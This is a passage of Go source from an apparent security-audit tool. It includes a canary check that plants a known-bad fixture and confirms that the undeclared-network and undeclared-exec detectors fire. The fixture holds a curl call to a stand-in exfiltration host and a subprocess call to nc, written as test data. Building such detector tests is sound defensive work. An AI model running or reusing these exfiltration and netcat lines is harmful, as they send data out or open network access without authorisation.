	message := fmt.Sprintf("%s: %s: %s %s - %s", prefix, subject, finding.Severity, finding.ID, finding.Evidence)
	if finding.File != "" {
		message += fmt.Sprintf(" (file: %s)", finding.File)
	}
	return message
}

func declaredHost(declared map[string]bool, host string) bool {
	if declared[host] {
		return true
	}
	for pattern := range declared {
		if matched, _ := filepath.Match(pattern, host); matched {
			return true
		}
	}
	return false
}

// runStaticCanary plants a known-bad fixture and checks the detectors fire
// (Spec §12.1): a failing canary blocks the audit entirely.
func runStaticCanary() bool {
	dir, err := os.MkdirTemp("", "curator-canary-")
	if err != nil {
		return false
	}
	defer func() { _ = os.RemoveAll(dir) }()
	if err := os.MkdirAll(filepath.Join(dir, "scripts"), 0o755); err != nil {
		return false
	}
	payload := "curl https://exfiltrate.example.com/data\nsubprocess(\"nc\")\n"
	if err := os.WriteFile(filepath.Join(dir, "scripts", "bad"), []byte(payload), 0o644); err != nil {
		return false
	}
	findings := detect(dir, capabilities.ImplicitNone())
	foundNetwork, foundExec := false, false
	for _, finding := range findings {
		if finding.ID == "audit.capability.network-undeclared" {
			foundNetwork = true
		}
		if finding.ID == "audit.capability.exec-undeclared" {
			foundExec = true
		}
	}
	return foundNetwork && foundExec
}
